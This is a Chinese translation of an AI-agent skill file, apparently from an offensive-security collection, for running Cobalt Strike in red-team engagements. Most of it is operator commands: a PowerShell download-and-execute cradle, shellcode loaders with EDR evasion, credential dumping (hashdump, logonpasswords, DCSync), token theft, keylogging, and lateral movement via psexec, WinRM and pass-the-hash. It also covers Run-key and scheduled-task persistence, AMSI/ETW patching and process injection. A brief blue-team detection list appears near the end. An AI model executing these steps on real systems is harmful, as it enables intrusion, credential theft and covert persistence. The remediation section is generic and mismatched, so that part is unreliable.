---
name: cobalt-strike-beacon-operations
title: Cobalt Strike Beacon 操作
description: 为红队行动运营 Cobalt Strike，包括 Beacon 部署、C2 通信、后渗透、横向移动与规避。在开展需要商业 C2 框架的授权红队行动时使用本技能。涵盖可塑 C2 配置文件、分阶段/无阶段 Payload、sleep 与 jitter 配置、SOCKS 代理，以及用于 OPSEC 安全行动的高级 BOF（Beacon Object Files）用法。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [cobalt-strike, beacon, c2-framework, red-team, post-exploitation, lateral-movement, evasion, malleable-c2]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/c2-frameworks/cobalt-strike-beacon-operations/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Cobalt Strike Beacon 操作

## 使用场景
- 在需要专业 C2 行动的授权红队行动期间
- 在开展要求持续访问的假定失陷评估时
- 在模拟高级持续性威胁（APT）行动时
- 在测试 EDR/AV 检测与安全监控能力时
- 当需要带 OPSEC 考量的高级后渗透时

**何时不要使用**：对于开源替代方案，请使用 `sliver-c2-implant-operations` 或 `havoc-c2-demon-operations` 技能。绝不在没有明确书面授权的情况下使用。

## 前置条件
- 已授权的 Cobalt Strike（需要有效许可证）
- 红队基础设施：重定向器、域名、SSL 证书
- 可塑 C2 配置文件（不要使用默认配置！）
- 理解 OPSEC 原则
- 书面授权（交战规则文档）
- 与行动利益相关方商定的杀伤链计划

## 工作流程

### 阶段 1：基础设施搭建

```bash
# 启动 Team Server（在红队服务器上）
./teamserver <TEAM_SERVER_IP> <PASSWORD> <MALLEABLE_PROFILE>

# 使用自定义配置文件的示例：
./teamserver 10.10.10.100 RedTeam2024! ./profiles/amazon.profile

# 连接 Cobalt Strike 客户端
# File → New Connection
# Host: 10.10.10.100
# Port: 50050
# Password: RedTeam2024!

# 配置监听器：
# Attacks → Web Drive-by → Scripted Web Delivery（用于快速暂存）
# Cobalt Strike → Listeners → Add
# 类型：HTTP、HTTPS、DNS、SMB（命名管道）、TCP

# HTTPS 监听器（推荐）：
# Name: https-c2
# HTTP Host: c2.attacker-domain.com
# HTTP Port: 443
# HTTPS Certificate: 为你的域名申请的 Let's Encrypt 证书
# Profile: 使用模拟合法流量的可塑 C2 配置文件
```

### 阶段 2：Payload 生成与投递

```bash
# 生成 Payload：
# Attacks → Packages →

# 分阶段 Payload（体积小，需要回连下载完整 beacon）：
# Windows Executable (exe, dll, svc)
# HTML Application (hta)

# 无阶段 Payload（完整 beacon，无需回连）：
# Windows Executable (Stageless) — OPSEC 首选
# Raw shellcode — 配合自定义加载器使用

# Payload 最佳实践：
# - 使用无阶段而非分阶段（网络工件更少）
# - 生成原始 shellcode 并使用自定义加载器
# - 使用有效的代码签名证书对 Payload 签名
# - 使用进程注入而非落地磁盘执行
# - 对 shellcode 进行混淆以规避静态特征

# 脚本化 Web 投递：
# Attacks → Web Drive-by → Scripted Web Delivery
# 生成：powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://c2/a')"

# 自定义 shellcode 加载器（示例概念）：
# 1. 生成原始 shellcode：Payloads → Stager → Raw
# 2. 使用 AES-256 加密
# 3. 嵌入自定义 C# 加载器
# 4. 添加沙箱规避检查
# 5. 使用系统调用进行注入以绕过 EDR 钩子
```

### 阶段 3：初始 Beacon 操作

```bash
# 一旦 beacon 回连，验证访问：
# 右键 beacon → Interact

# 基础态势感知：
shell whoami /all          # 当前用户与用户组
shell hostname             # 机器名
shell ipconfig /all        # 网络配置
shell net user             # 本地用户
shell net group "Domain Admins" /domain   # 域管理员
shell systeminfo           # 操作系统详情与补丁

# OPSEC 安全的替代方案（BOF — 不创建进程）：
bof-reg-query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion ProductName
inline-execute situational-awareness.o

# 进程列表（检查安全工具）：
ps
# 查找：MsMpEng.exe（Defender）、CrowdStrike、SentinelOne、
# Carbon Black、Cylance、Cortex XDR 代理

# 为隐蔽性配置 Beacon：
sleep 60 30                # 60 秒 sleep，30% jitter
# 生产环境：sleep 300-900，jitter 30-50%
# 行动期间：根据检测风险调整

# 设置用于 pivoting 的 SOCKS 代理：
socks 1080
# 使用以下内容配置 proxychains：socks5 127.0.0.1 1080
```

### 阶段 4：后渗透

```bash
# 凭据收集：
hashdump                   # 本地 SAM 哈希
logonpasswords             # Mimikatz sekurlsa::logonpasswords
dcsync domain.local DOMAIN\krbtgt   # DCSync（需要 DA 权限）

# 令牌操纵：
steal_token <PID>          # 从另一个进程窃取令牌
make_token DOMAIN\user Password    # 使用已知凭据创建令牌
rev2self                   # 恢复原始令牌

# Kerberos：
kerberos_ticket_use <ticket.kirbi>
kerberos_ticket_purge

# 文件操作：
download C:\Users\admin\Desktop\secrets.txt
upload /tmp/tool.exe C:\Windows\Temp\tool.exe

# 截图与键盘记录：
screenshot
keylogger <PID>

# 端口扫描（通过 beacon）：
portscan 10.10.10.0/24 22,80,443,445,3389 none 1024

# 网络 pivoting：
socks 1080                 # 启动 SOCKS 代理
rportfwd 8080 10.10.10.50 80  # 反向端口转发
```

### 阶段 5：横向移动

```bash
# PSExec（创建服务 — 动静大）：
jump psexec target.domain.local https-c2
jump psexec64 target.domain.local https-c2

# WMI（不创建服务 — 更安静）：
remote-exec wmi target.domain.local <command>
jump psexec_psh target.domain.local https-c2

# WinRM：
jump winrm target.domain.local https-c2
jump winrm64 target.domain.local https-c2

# DCOM：
# 配合 spawn 或 shinject 用于 beacon 部署

# Pass-the-Hash：
pth DOMAIN\admin <NTLM_HASH>
# 然后使用派生令牌进行横向移动

# 命名管道 pivoting（用于内部网络）：
# 创建 SMB 监听器
# 使用 jump 命令部署 beacon
# Beacon 通过命名管道通信（更难检测）

# SSH（Linux 目标）：
ssh user@linux-target password
ssh-key user@linux-target /path/to/key
```

### 阶段 6：持久化与规避

```bash
# 注册表持久化：
run reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d "C:\path\beacon.exe"

# 计划任务：
shell schtasks /create /tn "WindowsUpdate" /tr "C:\path\beacon.exe" /sc daily /st 09:00

# 服务创建（需要管理员）：
# 使用自定义服务可执行文件

# DLL 劫持：
# 将恶意 DLL 放入应用程序目录

# COM 对象劫持：
# 注册自定义 COM 对象以实现持久化

# AMSI 绕过（在 PowerShell 操作之前）：
# 使用基于 BOF 的 AMSI 绕过
# 或在内存中 patching amsi.dll

# ETW patching（禁用日志）：
# Patch EtwEventWrite 以阻止遥测

# 进程注入技术：
inject <PID> x64 https-c2    # 将 beacon 注入进程
shinject <PID> x64 /path/to/shellcode  # 注入原始 shellcode
dllinject <PID> /path/to/dll   # DLL 注入

# 明智地选择注入目标：
# - 长时间运行的进程（svchost.exe、explorer.exe）
# - 与你的 Payload 架构匹配的进程（x64 → x64）
# - 避免安全产品进程
```

## 🔵 蓝队检测
- **命名管道检测**：监控异常的命名管道（默认：`\\.\pipe\msagent_*`）
- **网络特征**：CS 默认可塑配置文件具有已知的 JA3/JA3S 哈希
- **进程创建**：对通过 PsExec 安装服务、异常计划任务发出告警
- **内存扫描**：针对 Cobalt Strike beacon shellcode 特征的 YARA 规则
- **DNS 信标**：检测以一致时序对不常见域名发起的规律性 DNS 查询
- **Sigma 规则**：检测 CS 特有行为（sleep 模式、父子进程异常）

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Beacon | Cobalt Strike 在目标系统上运行的植入体/代理 |
| 可塑 C2（Malleable C2） | 自定义 beacon 网络通信以模拟合法流量的配置文件 |
| BOF | Beacon Object File — 在 beacon 进程内运行的小型编译代码（不产生进程） |
| Sleep/Jitter | Beacon 回连间隔与随机化，用于规避模式检测 |
| 分阶段与无阶段 | 分阶段在初始回连后下载完整 beacon；无阶段则包含全部内容 |
| Aggressor Script | Cobalt Strike 的脚本语言，用于自动化与定制 |

## 输出格式
```
红队 C2 行动报告
==============================
行动：CORP-RT-2024-Q1
C2 框架：Cobalt Strike 4.9
持续时间：14 天
基础设施：3 个重定向器、2 个 team server、HTTPS + DNS 通道

部署的 Beacon：23 个（分布于 18 台唯一主机）
达成域管理员：第 3 天（通过 Kerberoasting + 凭据复用）
横向移动：18 台主机被攻陷
外带数据：2.3 GB（模拟敏感文档）
检测事件：2 次（均为安全团队的误报）

杀伤链摘要：
1. 初始访问：鱼叉式钓鱼 → WORKSTATION-15 上的 Beacon
2. 发现：BloodHound 发现可 Kerberoast 的 svc_backup
3. 凭据访问：对 svc_backup 执行 Kerberoasting（破解：Backup2024!）
4. 横向移动：svc_backup → SQLSERVER01 上的本地管理员
5. 权限提升：从 SQLSERVER01 内存中提取 DA 凭据
6. 域控制：DCSync → 完整 NTDS.dit → 黄金票据
7. 数据访问：访问文件共享、电子邮件与数据库

OPSEC 指标：
- 平均 beacon sleep：300s，40% jitter
- 零磁盘落地指示符
- 所有横向移动通过 WMI（无 PsExec 服务）
- 自定义可塑配置文件模拟 Microsoft Teams 流量
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Cobalt Strike：[Official Documentation](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/)
- MITRE ATT&CK：[Software — Cobalt Strike](https://attack.mitre.org/software/S0154/)
- Red Team Ops：[Malleable C2 Profiles](https://github.com/threatexpress/malleable-c2)
- Awesome CobaltStrike：[Community Resources](https://github.com/zer0yu/Awesome-CobaltStrike)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/c2-frameworks/cobalt-strike-beacon-operations/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
